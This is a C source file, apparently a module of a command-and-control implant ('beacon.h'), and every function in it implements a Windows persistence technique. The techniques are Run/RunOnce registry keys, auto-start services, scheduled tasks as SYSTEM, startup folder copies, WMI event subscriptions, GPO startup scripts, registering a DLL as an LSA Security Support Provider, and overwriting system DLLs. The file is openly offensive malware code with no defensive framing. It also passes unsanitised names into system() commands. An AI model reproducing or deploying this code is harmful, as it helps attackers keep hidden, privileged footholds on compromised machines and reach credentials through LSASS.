/*
 * persistence.c — Multiple Persistence Mechanisms
 * Registry, scheduled tasks, services, WMI, startup folder
 */

#include "beacon.h"

// ─── Registry Persistence ─────────────────────────────────────

int persistence_registry_run(const char* name, const char* path) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                     "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                     0, KEY_WRITE, &hKey) != ERROR_SUCCESS) {
        return 0;
    }
    
    RegSetValueExA(hKey, name, 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
    RegCloseKey(hKey);
    return 1;
}

int persistence_registry_run_once(const char* name, const char* path) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                     "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
                     0, KEY_WRITE, &hKey) != ERROR_SUCCESS) {
        return 0;
    }
    
    RegSetValueExA(hKey, name, 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
    RegCloseKey(hKey);
    return 1;
}

int persistence_registry_services(const char* name, const char* path) {
    HKEY hKey;
    char key_path[256];
    sprintf(key_path, "SYSTEM\\CurrentControlSet\\Services\\%s", name);
    
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, key_path, 0, NULL, 0,
                        KEY_WRITE, NULL, &hKey, NULL) != ERROR_SUCCESS) {
        return 0;
    }
    
    RegSetValueExA(hKey, "ImagePath", 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
    DWORD start_type = 2;  // AUTO_START
    RegSetValueExA(hKey, "Start", 0, REG_DWORD, (BYTE*)&start_type, sizeof(DWORD));
    RegCloseKey(hKey);
    return 1;
}

int persistence_registry_wallpaper(const char* path) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                     "Control Panel\\Desktop",
                     0, KEY_WRITE, &hKey) != ERROR_SUCCESS) {
        return 0;
    }
    
    RegSetValueExA(hKey, "Wallpaper", 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
    RegSetValueExA(hKey, "WallpaperStyle", 0, REG_SZ, (BYTE*)"2", 2);
    RegCloseKey(hKey);
    
    // Refresh desktop
    SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, (PVOID)path, SPIF_UPDATEINIFILE);
    return 1;
}

// ─── Scheduled Task Persistence ──────────────────────────────

int persistence_schtask_onlogon(const char* name, const char* path) {
    char cmd[1024];
    sprintf(cmd, "schtasks /create /tn \"%s\" /tr \"%s\" /sc onlogon /f", name, path);
    return system(cmd) == 0 ? 1 : 0;
}

int persistence_schtask_daily(const char* name, const char* path, const char* time) {
    char cmd[1024];
    sprintf(cmd, "schtasks /create /tn \"%s\" /tr \"%s\" /sc daily /st %s /f", name, path, time);
    return system(cmd) == 0 ? 1 : 0;
}

int persistence_schtask_system(const char* name, const char* path) {
    char cmd[1024];
    sprintf(cmd, "schtasks /create /tn \"%s\" /tr \"%s\" /sc onstart /ru SYSTEM /f", name, path);
    return system(cmd) == 0 ? 1 : 0;
}

// ─── Service Persistence ──────────────────────────────────────

int persistence_service_create(const char* name, const char* path, const char* display) {
    char cmd[1024];
    sprintf(cmd, "sc create \"%s\" binPath= \"%s\" displayName= \"%s\" start= auto", name, path, display);
    return system(cmd) == 0 ? 1 : 0;
}

int persistence_service_start(const char* name) {
    char cmd[1024];
    sprintf(cmd, "sc start \"%s\"", name);
    return system(cmd) == 0 ? 1 : 0;
}

int persistence_service_delete(const char* name) {
    char cmd[1024];
    sprintf(cmd, "sc delete \"%s\"", name);
    return system(cmd) == 0 ? 1 : 0;
}

// ─── Startup Folder ───────────────────────────────────────────

int persistence_startup_folder(const char* path) {
    char startup_path[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startup_path))) {
        strcat(startup_path, "\\");
        strcat(startup_path, PathFindFileNameA(path));
        return CopyFileA(path, startup_path, FALSE) ? 1 : 0;
    }
    return 0;
}

int persistence_startup_common(const char* path) {
    char startup_path[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_COMMON_STARTUP, NULL, 0, startup_path))) {
        strcat(startup_path, "\\");
        strcat(startup_path, PathFindFileNameA(path));
        return CopyFileA(path, startup_path, FALSE) ? 1 : 0;
    }
    return 0;
}

// ─── WMI Persistence ──────────────────────────────────────────

int persistence_wmi(const char* name, const char* path) {
    char cmd[1024];
    sprintf(cmd, "wmic /namespace:\\\\root\\subscription path __EventFilter create name=\"%s\", "
            "eventnamespace='root\\cimv2', query=\"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE "
            "TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'\"", name);
    system(cmd);
    
    sprintf(cmd, "wmic /namespace:\\\\root\\subscription path CommandLineEventConsumer create "
            "name=\"%s_consumer\", CommandLineTemplate=\"%s\"", name, path);
    system(cmd);
    
    return 1;
}

// ─── GPO Persistence ──────────────────────────────────────────

int persistence_gpo_startup_script(const char* name, const char* path) {
    // GPO startup script
    char gpo_path[MAX_PATH];
    GetSystemDirectoryA(gpo_path, MAX_PATH);
    strcat(gpo_path, "\\GroupPolicy\\Machine\\Scripts\\Startup");
    CreateDirectoryA(gpo_path, NULL);
    
    char cmd[1024];
    sprintf(cmd, "copy \"%s\" \"%s\\%s\"", path, gpo_path, PathFindFileNameA(path));
    system(cmd);
    
    // Update GPO registry
    HKEY hKey;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
                       "SOFTWARE\\Policies\\Microsoft\\Windows\\System\\Scripts\\Startup",
                       0, NULL, 0, KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, name, 0, REG_SZ, (BYTE*)path, (DWORD)strlen(path) + 1);
        RegCloseKey(hKey);
    }
    return 1;
}

// ─── SSP Persistence ──────────────────────────────────────────

int persistence_ssp(const char* dll_path) {
    // Add DLL as Security Support Provider
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
                     "SYSTEM\\CurrentControlSet\\Control\\Lsa",
                     0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {
        // Get existing SSP list
        char ssp_list[1024] = {0};
        DWORD size = sizeof(ssp_list);
        RegQueryValueExA(hKey, "Security Packages", NULL, NULL, (BYTE*)ssp_list, &size);
        
        // Append new DLL
        if (strlen(ssp_list) > 0) {
            strcat(ssp_list, " ");
        }
        strcat(ssp_list, PathFindFileNameA(dll_path));
        
        RegSetValueExA(hKey, "Security Packages", 0, REG_SZ, (BYTE*)ssp_list, (DWORD)strlen(ssp_list) + 1);
        RegCloseKey(hKey);
        
        // Copy DLL to system folder
        char system_path[MAX_PATH];
        GetSystemDirectoryA(system_path, MAX_PATH);
        strcat(system_path, "\\");
        strcat(system_path, PathFindFileNameA(dll_path));
        CopyFileA(dll_path, system_path, FALSE);
        
        return 1;
    }
    return 0;
}

// ─── DLL Hijacking ────────────────────────────────────────────

int persistence_dll_hijack(const char* target_dll, const char* fake_dll) {
    // Find target application directory
    char sys_path[MAX_PATH];
    GetSystemDirectoryA(sys_path, MAX_PATH);
    strcat(sys_path, "\\");
    strcat(sys_path, target_dll);
    
    char app_path[MAX_PATH];
    GetWindowsDirectoryA(app_path, MAX_PATH);
    strcat(app_path, "\\");
    strcat(app_path, target_dll);
    
    // Replace with fake DLL
    if (CopyFileA(fake_dll, sys_path, FALSE) || CopyFileA(fake_dll, app_path, FALSE)) {
        return 1;
    }
    return 0;
}
